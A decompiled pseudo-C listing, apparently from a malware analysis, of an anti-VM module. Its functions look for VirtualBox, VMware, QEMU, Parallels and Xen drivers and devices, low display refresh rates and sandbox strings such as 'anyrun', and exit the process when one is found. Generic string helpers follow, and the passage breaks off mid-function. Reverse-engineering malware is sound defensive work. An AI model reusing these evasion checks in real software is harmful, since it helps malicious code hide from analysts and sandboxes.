/*
 * agent/antivm.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 96   range: 0x140001500 - 0x140004680
 *
 * decrypted strings in this module:
 *   0x1400015c0  "user32.dll"
 *   0x140001610  "EnumDisplaySettingsW"
 *   0x140001850  "VBoxMouse.sys"
 *   0x1400018a0  "VBoxGuest.sys"
 *   0x1400018f0  "VBoxSF.sys"
 *   0x140001940  "VBoxVideo.sys"
 *   0x140001990  "vmmouse.sys"
 *   0x1400019e0  "vmhgfs.sys"
 *   0x140001a30  "vm3dmp.sys"
 *   0x140001a80  "vmci.sys"
 *   0x140001ad0  "vmxnet.sys"
 *   0x140001b20  "qemupciserial.sys"
 *   0x140001b70  "qemupcivideo.sys"
 *   0x140001bc0  "qemupci.sys"
 *   0x140001c10  "prl_boot.sys"
 *   0x140001c60  "prl_eth.sys"
 *   0x140001cb0  "prl_fs.sys"
 *   0x140001d00  "prl_memdev.sys"
 *   0x140001d50  "prl_usb_mouse.sys"
 *   0x140001da0  "xen.sys"
 *   0x140001df0  "xenfilt.sys"
 *   0x140001e40  "xenvbd.sys"
 *   0x140001e90  "vboxdrv.sys"
 *   0x140001fc0  "\\.\VBoxMiniRdrDN"
 *   0x140002010  "\\.\HGFS"
 *   0x140002060  "\\.\prl_usb_mouse"
 *   0x1400035a0  "KVMKVMKVM"
 *   0x1400035f0  "VMwareVMware"
 *   0x140003640  "XenVMMXenVMM"
 *   0x140003690  "prl hyperv "
 *   0x1400036e0  "VBoxVBoxVBox"
 *   0x140003730  "QEMU"
 *   0x140003780  "KVM"
 *   0x1400037d0  "VMware"
 *   0x140003820  "Xen"
 *   0x140003870  "prl"
 *   0x1400038c0  "VBox"
 *   0x140003910  "QEMU"
 *   0x140003960  "Hyper"
 *   0x1400039b0  "Broadwell"
 *   0x140003a00  "EPYC"
 *   0x140003de0  "Microsoft Basic Render Driver"
 *   0x140003e30  "VMware SVGA II"
 *   0x140003e80  "VMware SVGA 3D"
 *   0x140003ed0  "VirtualBox Graphics Adapter"
 *   0x140003f20  "VirtualBox WDDM"
 *   0x140003f70  "QXL"
 *   0x140003fc0  "Virtio GPU"
 *   0x140004010  "Hyper-V Video"
 *   0x140004060  "Parallels Display Adapter"
 *   0x1400040b0  "Parallels Display Adapter (WDDM)"
 *   0x140004100  "Citrix Indirect Display Adapter"
 *   0x140004150  "Standard VGA Graphics Adapter"
 *   0x1400041a0  "anyrun GPU"
 *   0x1400041f0  "VMware"
 *   0x140004240  "VirtualBox"
 *   0x140004290  "QXL"
 *   0x1400042e0  "Virtio"
 *   0x140004330  "Hyper-V"
 *   0x140004380  "Parallels"
 *   0x1400043d0  "Citrix"
 *   0x140004420  "anyrun"
 *   0x140004470  "d3d9.dll"
 *   0x1400044c0  "Direct3DCreate9"
 *   0x140004630  "Broadwell"
 *   0x140004680  "G6900"
 */

/* ---- antivm_check_display @ 0x140001500 ---- */
void antivm_check_display(void)

{
  LPCSTR pCVar1;
  HMODULE hModule;
  FARPROC pFVar2;
  INT_PTR IVar3;
  ulonglong local_f8;
  undefined1 local_dc [68];
  undefined2 local_98;
  uint local_24;
  
  pCVar1 = (LPCSTR)str_1400015c0() /* "user32.dll" */;
  hModule = LoadLibraryA(pCVar1);
  if (hModule != (HMODULE)0x0) {
    pCVar1 = (LPCSTR)str_140001610() /* "EnumDisplaySettingsW" */;
    pFVar2 = GetProcAddress(hModule,pCVar1);
    if (pFVar2 != (FARPROC)0x0) {
      for (local_f8 = 0; local_f8 < 0xdc; local_f8 = local_f8 + 1) {
        local_dc[local_f8] = 0;
      }
      local_98 = 0xdc;
      IVar3 = (*pFVar2)(0,0xffffffff,local_dc);
      if (((int)IVar3 != 0) && (local_24 < 0x32)) {
                    /* WARNING: Subroutine does not return */
        ExitProcess(0);
      }
    }
  }
  return;
}

/* ---- str_1400015c0 @ 0x1400015c0 ---- */
longlong str_1400015c0(void)

{
  FUN_1400a49b0(0x1400a7123,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xdd);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xdd;
}

/* ---- str_140001610 @ 0x140001610 ---- */
longlong str_140001610(void)

{
  FUN_1400a4bf0(0x1400a712e,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xf0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xf0;
}

/* ---- antivm_check_drivers @ 0x140001660 ---- */
void antivm_check_drivers(void)

{
  HMODULE pHVar1;
  undefined1 uStack0000000000000000;
  longlong *local_c8;
  longlong local_a8;
  longlong local_a0;
  longlong local_98;
  longlong local_90;
  longlong local_88;
  longlong local_80;
  longlong local_78;
  longlong local_70;
  longlong local_68;
  longlong local_60;
  longlong local_58;
  longlong local_50;
  longlong local_48;
  longlong local_40;
  longlong local_38;
  longlong local_30;
  longlong local_28;
  longlong local_20;
  longlong local_18;
  longlong local_10;
  longlong local_8;
  
  local_a8 = str_140001850() /* "VBoxMouse.sys" */;
  local_a0 = str_1400018a0() /* "VBoxGuest.sys" */;
  local_98 = str_1400018f0() /* "VBoxSF.sys" */;
  local_90 = str_140001940() /* "VBoxVideo.sys" */;
  local_88 = str_140001990() /* "vmmouse.sys" */;
  local_80 = str_1400019e0() /* "vmhgfs.sys" */;
  local_78 = str_140001a30() /* "vm3dmp.sys" */;
  local_70 = str_140001a80() /* "vmci.sys" */;
  local_68 = str_140001ad0() /* "vmxnet.sys" */;
  local_60 = str_140001b20() /* "qemupciserial.sys" */;
  local_58 = str_140001b70() /* "qemupcivideo.sys" */;
  local_50 = str_140001bc0() /* "qemupci.sys" */;
  local_48 = str_140001c10() /* "prl_boot.sys" */;
  local_40 = str_140001c60() /* "prl_eth.sys" */;
  local_38 = str_140001cb0() /* "prl_fs.sys" */;
  local_30 = str_140001d00() /* "prl_memdev.sys" */;
  local_28 = str_140001d50() /* "prl_usb_mouse.sys" */;
  local_20 = str_140001da0() /* "xen.sys" */;
  local_18 = str_140001df0() /* "xenfilt.sys" */;
  local_10 = str_140001e40() /* "xenvbd.sys" */;
  local_8 = str_140001e90() /* "vboxdrv.sys" */;
  local_c8 = &local_a8;
  while( true ) {
    if (local_c8 == (longlong *)&uStack0000000000000000) {
      return;
    }
    pHVar1 = GetModuleHandleA((LPCSTR)*local_c8);
    if (pHVar1 != (HMODULE)0x0) break;
    local_c8 = local_c8 + 1;
  }
                    /* WARNING: Subroutine does not return */
  ExitProcess(0);
}

/* ---- str_140001850 @ 0x140001850 ---- */
longlong str_140001850(void)

{
  FUN_1400a4c50(0x1400a7143,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x105);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x105;
}

/* ---- str_1400018a0 @ 0x1400018a0 ---- */
longlong str_1400018a0(void)

{
  FUN_1400a4c50(0x1400a7151,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x113);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x113;
}

/* ---- str_1400018f0 @ 0x1400018f0 ---- */
longlong str_1400018f0(void)

{
  FUN_1400a49b0(0x1400a715f,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x121);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x121;
}

/* ---- str_140001940 @ 0x140001940 ---- */
longlong str_140001940(void)

{
  FUN_1400a4c50(0x1400a716a,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 300
               );
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 300;
}

/* ---- str_140001990 @ 0x140001990 ---- */
longlong str_140001990(void)

{
  FUN_1400a4cb0(0x1400a7178,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x13a);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x13a;
}

/* ---- str_1400019e0 @ 0x1400019e0 ---- */
longlong str_1400019e0(void)

{
  FUN_1400a49b0(0x1400a7184,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x146);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x146;
}

/* ---- str_140001a30 @ 0x140001a30 ---- */
longlong str_140001a30(void)

{
  FUN_1400a49b0(0x1400a718f,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x151);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x151;
}

/* ---- str_140001a80 @ 0x140001a80 ---- */
longlong str_140001a80(void)

{
  FUN_1400a4d10(0x1400a719a,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x15c);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x15c;
}

/* ---- str_140001ad0 @ 0x140001ad0 ---- */
longlong str_140001ad0(void)

{
  FUN_1400a49b0(0x1400a71a3,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x165);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x165;
}

/* ---- str_140001b20 @ 0x140001b20 ---- */
longlong str_140001b20(void)

{
  FUN_1400a4d70(0x1400a71ae,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x170);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x170;
}

/* ---- str_140001b70 @ 0x140001b70 ---- */
longlong str_140001b70(void)

{
  FUN_1400a4dd0(0x1400a71c0,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 400
               );
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 400;
}

/* ---- str_140001bc0 @ 0x140001bc0 ---- */
longlong str_140001bc0(void)

{
  FUN_1400a4cb0(0x1400a71d1,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x1a1);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x1a1;
}

/* ---- str_140001c10 @ 0x140001c10 ---- */
longlong str_140001c10(void)

{
  FUN_1400a4e30(0x1400a71dd,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x1ad);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x1ad;
}

/* ---- str_140001c60 @ 0x140001c60 ---- */
longlong str_140001c60(void)

{
  FUN_1400a4cb0(0x1400a71ea,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x1ba);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x1ba;
}

/* ---- str_140001cb0 @ 0x140001cb0 ---- */
longlong str_140001cb0(void)

{
  FUN_1400a49b0(0x1400a71f6,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x1c6);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x1c6;
}

/* ---- str_140001d00 @ 0x140001d00 ---- */
longlong str_140001d00(void)

{
  FUN_1400a4e90(0x1400a7201,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x1d1);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x1d1;
}

/* ---- str_140001d50 @ 0x140001d50 ---- */
longlong str_140001d50(void)

{
  FUN_1400a4d70(0x1400a7210,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x1e0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x1e0;
}

/* ---- str_140001da0 @ 0x140001da0 ---- */
longlong str_140001da0(void)

{
  FUN_1400a4b90(0x1400a7222,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x1f2);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x1f2;
}

/* ---- str_140001df0 @ 0x140001df0 ---- */
longlong str_140001df0(void)

{
  FUN_1400a4cb0(0x1400a722a,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x1fa);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x1fa;
}

/* ---- str_140001e40 @ 0x140001e40 ---- */
longlong str_140001e40(void)

{
  FUN_1400a49b0(0x1400a7236,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x206);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x206;
}

/* ---- str_140001e90 @ 0x140001e90 ---- */
longlong str_140001e90(void)

{
  FUN_1400a4cb0(0x1400a7241,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x211);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x211;
}

/* ---- antivm_check_devices @ 0x140001ee0 ---- */
void antivm_check_devices(void)

{
  HANDLE hObject;
  undefined1 uStack0000000000000000;
  longlong *local_40;
  longlong local_18;
  longlong local_10;
  longlong local_8;
  
  local_18 = str_140001fc0() /* "\\.\VBoxMiniRdrDN" */;
  local_10 = str_140002010() /* "\\.\HGFS" */;
  local_8 = str_140002060() /* "\\.\prl_usb_mouse" */;
  local_40 = &local_18;
  while( true ) {
    if (local_40 == (longlong *)&uStack0000000000000000) {
      return;
    }
    hObject = CreateFileA((LPCSTR)*local_40,0,0,(LPSECURITY_ATTRIBUTES)0x0,3,0,(HANDLE)0x0);
    if (hObject != (HANDLE)0xffffffffffffffff) break;
    local_40 = local_40 + 1;
  }
  CloseHandle(hObject);
                    /* WARNING: Subroutine does not return */
  ExitProcess(0);
}

/* ---- str_140001fc0 @ 0x140001fc0 ---- */
longlong str_140001fc0(void)

{
  FUN_1400a4d70(0x1400a724d,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x220);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x220;
}

/* ---- str_140002010 @ 0x140002010 ---- */
longlong str_140002010(void)

{
  FUN_1400a4d10(0x1400a725f,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x232);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x232;
}

/* ---- str_140002060 @ 0x140002060 ---- */
longlong str_140002060(void)

{
  FUN_1400a4d70(0x1400a7268,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x240);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x240;
}

/* ---- FUN_1400020b0 @ 0x1400020b0 ---- */
int FUN_1400020b0(byte *param_1,byte *param_2)

{
  bool bVar1;
  byte *local_10;
  byte *local_8;
  
  local_10 = param_1;
  local_8 = param_2;
  while( true ) {
    bVar1 = false;
    if (*local_10 != 0) {
      bVar1 = *local_10 == *local_8;
    }
    if (!bVar1) break;
    local_10 = local_10 + 1;
    local_8 = local_8 + 1;
  }
  return (uint)*local_10 - (uint)*local_8;
}

/* ---- FUN_140002120 @ 0x140002120 ---- */
char * FUN_140002120(char *param_1,char *param_2)

{
  bool bVar1;
  char *local_30;
  char *local_28;
  char *local_20;
  char *local_18;
  
  if (*param_2 == '\0') {
    local_18 = param_1;
  }
  else {
    for (local_28 = param_1; *local_28 != '\0'; local_28 = local_28 + 1) {
      local_20 = local_28;
      local_30 = param_2;
      while( true ) {
        bVar1 = false;
        if ((*local_20 != '\0') && (bVar1 = false, *local_30 != '\0')) {
          bVar1 = *local_20 == *local_30;
        }
        if (!bVar1) break;
        local_20 = local_20 + 1;
        local_30 = local_30 + 1;
      }
      if (*local_30 == '\0') {
        return local_28;
      }
    }
    local_18 = (char *)0x0;
  }
  return local_18;
}

/* ---- FUN_140002200 @ 0x140002200 ---- */
undefined1 * FUN_140002200(undefined1 *param_1,undefined1 *param_2,longlong param_3)

{
  undefined1 *local_28;
  undefined1 *local_20;
  longlong local_10;
  
  local_28 = param_2;
  local_20 = param_1;
  local_10 = param_3;
  while (local_10 != 0) {
    *local_20 = *local_28;
    local_28 = local_28 + 1;
    local_20 = local_20 + 1;
    local_10 = local_10 + -1;
  }
  return param_1;
}

/* ---- FUN_140002270 @ 0x140002270 ---- */
undefined4 FUN_140002270(longlong param_1,ulonglong param_2,longlong param_3)

{
  bool bVar1;
  undefined4 local_34;
  ulonglong local_30;
  ulonglong local_28;
  ulonglong local_20;
  
  if ((param_1 == 0) || (param_3 == 0)) {
    local_34 = 0x16;
  }
  else {
    local_30 = 0;
    while( true ) {
      bVar1 = false;
      if (local_30 < param_2) {
        bVar1 = *(short *)(param_1 + local_30 * 2) != 0;
      }
      if (!bVar1) break;
      local_30 = local_30 + 1;
    }
    if (local_30 == param_2) {
      local_34 = 0x22;
    }
    else {
      for (local_28 = 0; *(short *)(param_3 + local_28 * 2) != 0; local_28 = local_28 + 1) {
      }
      if (param_2 < local_30 + local_28 + 1) {
        local_34 = 0x22;
      }
      else {
        for (local_20 = 0; local_20 < local_28; local_20 = local_20 + 1) {
          *(undefined2 *)(param_1 + (local_30 + local_20) * 2) =
               *(undefined2 *)(param_3 + local_20 * 2);
        }
        *(undefined2 *)(param_1 + (local_30 + local_28) * 2) = 0;
        local_34 = 0;
      }
    }
  }
  return local_34;
}

/* ---- FUN_1400023c0 @ 0x1400023c0 ---- */
longlong FUN_1400023c0(longlong param_1)

{
  longlong local_18;
  longlong local_8;
  
  if (param_1 == 0) {
    local_8 = 0;
  }
  else {
    for (local_18 = 0; *(short *)(param_1 + local_18 * 2) != 0; local_18 = local_18 + 1) {
    }
    local_8 = local_18;
  }
  return local_8;
}

/* ---- FUN_140002420 @ 0x140002420 ---- */
undefined1 * FUN_140002420(undefined1 *param_1,undefined1 param_2,longlong param_3)

{
  undefined1 *local_18;
  longlong local_8;
  
  local_18 = param_1;
  local_8 = param_3;
  while (local_8 != 0) {
    *local_18 = param_2;
    local_18 = local_18 + 1;
    local_8 = local_8 + -1;
  }
  return param_1;
}

/* ---- FUN_140002480 @ 0x140002480 ---- */
undefined4 FUN_140002480(ushort *param_1,ushort *param_2)

{
  undefined4 uVar1;
  bool bVar2;
  ushort local_1c;
  ushort local_1a;
  ushort *local_18;
  undefined4 local_c;
  ushort *local_8;
  
  if (param_1 != (ushort *)0x0) {
    local_18 = param_1;
    local_8 = param_2;
    if (param_2 != (ushort *)0x0) {
      while( true ) {
        bVar2 = false;
        if (*local_18 != 0) {
          bVar2 = *local_8 != 0;
        }
        if (!bVar2) {
          if ((*local_18 == 0) && (*local_8 == 0)) {
            return 0;
          }
          uVar1 = 0xffffffff;
          if (*local_18 != 0) {
            uVar1 = 1;
          }
          return uVar1;
        }
        local_1a = *local_18;
        local_1c = *local_8;
        if ((0x40 < local_1a) && (local_1a < 0x5b)) {
          local_1a = local_1a + 0x20;
        }
        if ((0x40 < local_1c) && (local_1c < 0x5b)) {
          local_1c = local_1c + 0x20;
        }
        if (local_1a != local_1c) break;
        local_18 = local_18 + 1;
        local_8 = local_8 + 1;
      }
      local_c = 1;
      if (local_1a < local_1c) {
        local_c = 0xffffffff;
      }
      goto LAB_1400025de;
    }
  }
  if (param_1 == param_2) {
    local_c = 0;
  }
  else {
    local_c = 0xffffffff;
    if (param_1 != (ushort *)0x0) {
      local_c = 1;
    }
  }
LAB_1400025de:
  return local_c;
}

/* ---- FUN_1400025f0 @ 0x1400025f0 ---- */
undefined4 FUN_1400025f0(undefined2 *param_1,ulonglong param_2,longlong param_3)

{
  ulonglong local_28;
  undefined4 local_1c;
  
  if (((param_1 == (undefined2 *)0x0) || (param_3 == 0)) || (param_2 == 0)) {
    local_1c = 1;
  }
  else {
    for (local_28 = 0; *(short *)(param_3 + local_28 * 2) != 0 && local_28 < param_2 - 1;
        local_28 = local_28 + 1) {
      param_1[local_28] = *(undefined2 *)(param_3 + local_28 * 2);
    }
    if (local_28 < param_2) {
      param_1[local_28] = 0;
      local_1c = 0;
    }
    else {
      *param_1 = 0;
      local_1c = 1;
    }
  }
  return local_1c;
}

/* ---- FUN_1400026d0 @ 0x1400026d0 ---- */
void FUN_1400026d0(SIZE_T param_1)

{
  VirtualAlloc((LPVOID)0x0,param_1,0x3000,4);
  return;
}

/* ---- FUN_140002700 @ 0x140002700 ---- */
void FUN_140002700(LPVOID param_1)

{
  if (param_1 != (LPVOID)0x0) {
    VirtualFree(param_1,0,0x8000);
  }
  return;
}

/* ---- FUN_140002730 @ 0x140002730 ---- */
int FUN_140002730(byte *param_1,byte *param_2,longlong param_3)

{
  bool bVar1;
  byte *local_20;
  int local_14;
  byte *local_10;
  longlong local_8;
  
  local_20 = param_1;
  local_10 = param_2;
  local_8 = param_3;
  while( true ) {
    bVar1 = false;
    if ((local_8 != 0) && (bVar1 = false, *local_20 != 0)) {
      bVar1 = *local_20 == *local_10;
    }
    if (!bVar1) break;
    local_20 = local_20 + 1;
    local_10 = local_10 + 1;
    local_8 = local_8 + -1;
  }
  if (local_8 == 0) {
    local_14 = 0;
  }
  else {
    local_14 = (uint)*local_20 - (uint)*local_10;
  }
  return local_14;
}

/* ---- FUN_1400027d0 @ 0x1400027d0 ---- */
void FUN_1400027d0(longlong param_1,longlong param_2,longlong param_3,ulonglong param_4)

{
  bool bVar1;
  ulonglong local_28;
  
  if (((param_1 != 0) && (param_3 != 0)) && (param_2 != 0)) {
    local_28 = 0;
    while( true ) {
      bVar1 = false;
      if ((local_28 < param_2 - 1U) && (bVar1 = false, local_28 < param_4)) {
        bVar1 = *(short *)(param_3 + local_28 * 2) != 0;
      }
      if (!bVar1) break;
      *(undefined2 *)(param_1 + local_28 * 2) = *(undefined2 *)(param_3 + local_28 * 2);
      local_28 = local_28 + 1;
    }
    *(undefined2 *)(param_1 + local_28 * 2) = 0;
  }
  return;
}

/* ---- FUN_140002880 @ 0x140002880 ---- */
void FUN_140002880(char *param_1,char *param_2)

{
  char cVar1;
  char *local_10;
  char *local_8;
  
  for (local_10 = param_1; local_8 = param_2, *local_10 != '\0'; local_10 = local_10 + 1) {
  }
  do {
    cVar1 = *local_8;
    *local_10 = cVar1;
    local_10 = local_10 + 1;
    local_8 = local_8 + 1;
  } while (cVar1 != '\0');
  return;
}

/* ---- FUN_1400028e0 @ 0x1400028e0 ---- */
int FUN_1400028e0(byte *param_1,byte *param_2,int param_3)

{
  byte *local_18;
  byte *local_10;
  int local_8;
  
  local_18 = param_1;
  local_10 = param_2;
  local_8 = param_3;
  while( true ) {
    if (local_8 < 1) {
      return 0;
    }
    if (((*local_18 != *local_10) || (*local_18 == 0)) || (*local_10 == 0)) break;
    local_18 = local_18 + 1;
    local_10 = local_10 + 1;
    local_8 = local_8 + -1;
  }
  return (uint)*local_18 - (uint)*local_10;
}

/* ---- FUN_140002980 @ 0x140002980 ---- */
bool FUN_140002980(char *param_1,char *param_2)

{
  bool bVar1;
  char *local_10;
  char *local_8;
  
  if ((param_1 != (char *)0x0) && (local_10 = param_1, local_8 = param_2, param_2 != (char *)0x0)) {
    while( true ) {
      bVar1 = false;
      if (*local_10 != '\0') {
        bVar1 = *local_8 != '\0';
      }
      if (!bVar1) {
        return *local_10 == *local_8;
      }
      if (*local_10 != *local_8) break;
      local_10 = local_10 + 1;
      local_8 = local_8 + 1;
    }
  }
  return false;
}

/* ---- FUN_140002a30 @ 0x140002a30 ---- */
void FUN_140002a30(undefined1 *param_1,undefined1 *param_2,longlong param_3)

{
  undefined1 *local_28;
  undefined1 *local_20;
  longlong local_18;
  
  local_28 = param_2;
  local_20 = param_1;
  local_18 = param_3;
  while (local_18 != 0) {
    *local_20 = *local_28;
    local_28 = local_28 + 1;
    local_20 = local_20 + 1;
    local_18 = local_18 + -1;
  }
  return;
}

/* ---- FUN_140002aa0 @ 0x140002aa0 ---- */
void FUN_140002aa0(undefined1 *param_1,longlong param_2)

{
  undefined1 *local_18;
  longlong local_10;
  
  local_18 = param_1;
  local_10 = param_2;
  while (local_10 != 0) {
    *local_18 = 0;
    local_18 = local_18 + 1;
    local_10 = local_10 + -1;
  }
  return;
}

/* ---- FUN_140002af0 @ 0x140002af0 ---- */
int FUN_140002af0(byte *param_1,byte *param_2)

{
  bool bVar1;
  byte local_16;
  byte local_15;
  byte *local_10;
  byte *local_8;
  
  local_10 = param_1;
  local_8 = param_2;
  do {
    bVar1 = false;
    if (*local_10 != 0) {
      bVar1 = *local_8 != 0;
    }
    if (!bVar1) {
      return (uint)*local_10 - (uint)*local_8;
    }
    local_15 = *local_10;
    local_16 = *local_8;
    if (('@' < (char)local_15) && ((char)local_15 < '[')) {
      local_15 = local_15 + 0x20;
    }
    if (('@' < (char)local_16) && ((char)local_16 < '[')) {
      local_16 = local_16 + 0x20;
    }
    local_10 = local_10 + 1;
    local_8 = local_8 + 1;
  } while (local_15 == local_16);
  return (int)(char)local_15 - (int)(char)local_16;
}

/* ---- FUN_140002bd0 @ 0x140002bd0 ---- */
int FUN_140002bd0(char *param_1,char *param_2)

{
  char *pcVar1;
  int *piVar2;
  bool bVar3;
  int local_res18 [4];
  int local_4c;
  char *local_48;
  char *local_40;
  char *local_38;
  int *local_30;
  char *local_28;
  int local_20;
  char local_b [11];
  
  local_30 = local_res18;
  local_38 = param_1;
  for (local_40 = param_2; *local_40 != '\0'; local_40 = local_40 + 1) {
    if (*local_40 == '%') {
      local_40 = local_40 + 1;
      if (*local_40 == 's') {
        piVar2 = local_30 + 2;
        local_28 = *(char **)local_30;
        while (local_30 = piVar2, *local_28 != '\0') {
          *local_38 = *local_28;
          local_38 = local_38 + 1;
          local_28 = local_28 + 1;
        }
      }
      else if (*local_40 == 'd') {
        piVar2 = local_30 + 2;
        local_4c = *local_30;
        local_b[2] = 0;
        bVar3 = local_4c < 0;
        pcVar1 = local_b + 2;
        if (bVar3) {
          local_4c = -local_4c;
        }
        do {
          local_48 = pcVar1;
          local_48[-1] = (char)(local_4c % 10) + '0';
          local_4c = local_4c / 10;
          pcVar1 = local_48 + -1;
        } while (local_4c != 0);
        if (bVar3) {
          local_48[-2] = '-';
          pcVar1 = local_48 + -2;
        }
        while (local_48 = pcVar1, local_30 = piVar2, *local_48 != '\0') {
          *local_38 = *local_48;
          pcVar1 = local_48 + 1;
          local_38 = local_38 + 1;
        }
      }
    }
    else {
      *local_38 = *local_40;
      local_38 = local_38 + 1;
    }
  }
  *local_38 = '\0';
  local_20 = (int)param_1;
  return (int)local_38 - local_20;
}

/* ---- FUN_140002dd0 @ 0x140002dd0 ---- */
undefined4 FUN_140002dd0(longlong param_1,longlong param_2,longlong param_3)

{
  ulonglong local_28;
  undefined4 local_1c;
  
  if (((param_1 == 0) || (param_3 == 0)) || (param_2 == 0)) {
    local_1c = 1;
  }
  else {
    for (local_28 = 0; *(char *)(param_3 + local_28) != '\0' && local_28 < param_2 - 1U;
        local_28 = local_28 + 1) {
      *(undefined1 *)(param_1 + local_28) = *(undefined1 *)(param_3 + local_28);
    }
    *(undefined1 *)(param_1 + local_28) = 0;
    if (*(char *)(param_3 + local_28) == '\0') {
      local_1c = 0;
    }
    else {
      local_1c = 2;
    }
  }
  return local_1c;
}

/* ---- FUN_140002ea0 @ 0x140002ea0 ---- */
longlong FUN_140002ea0(longlong param_1,longlong param_2,longlong param_3)

{
  bool bVar1;
  ulonglong local_28;
  
  if (((param_1 != 0) && (param_2 != 0)) && (param_3 != 0)) {
    local_28 = 0;
    while( true ) {
      bVar1 = false;
      if (local_28 < param_3 - 1U) {
        bVar1 = *(char *)(param_2 + local_28) != '\0';
      }
      if (!bVar1) break;
      *(undefined1 *)(param_1 + local_28) = *(undefined1 *)(param_2 + local_28);
      local_28 = local_28 + 1;
    }
    *(undefined1 *)(param_1 + local_28) = 0;
  }
  return param_1;
}

/* ---- FUN_140002f50 @ 0x140002f50 ---- */
void FUN_140002f50(short *param_1,ushort param_2)

{
  *param_1 = (short)((param_2 / 1000) % 10) + 0x30;
  param_1[1] = (short)((param_2 / 100) % 10) + 0x30;
  param_1[2] = (short)((param_2 / 10) % 10) + 0x30;
  param_1[3] = param_2 % 10 + 0x30;
  return;
}

/* ---- FUN_140002ff0 @ 0x140002ff0 ---- */
void FUN_140002ff0(short *param_1,ushort param_2)

{
  *param_1 = param_2 / 10 + 0x30;
  param_1[1] = param_2 % 10 + 0x30;
  return;
}

/* ---- FUN_140003040 @ 0x140003040 ---- */
void FUN_140003040(ushort *param_1,short *param_2)

{
  FUN_140002f50(param_2,*param_1);
  param_2[4] = 0x2d;
  FUN_140002ff0(param_2 + 5,param_1[1]);
  param_2[7] = 0x2d;
  FUN_140002ff0(param_2 + 8,param_1[3]);
  param_2[10] = 0x54;
  FUN_140002ff0(param_2 + 0xb,param_1[4]);
  param_2[0xd] = 0x3a;
  FUN_140002ff0(param_2 + 0xe,param_1[5]);
  param_2[0x10] = 0x3a;
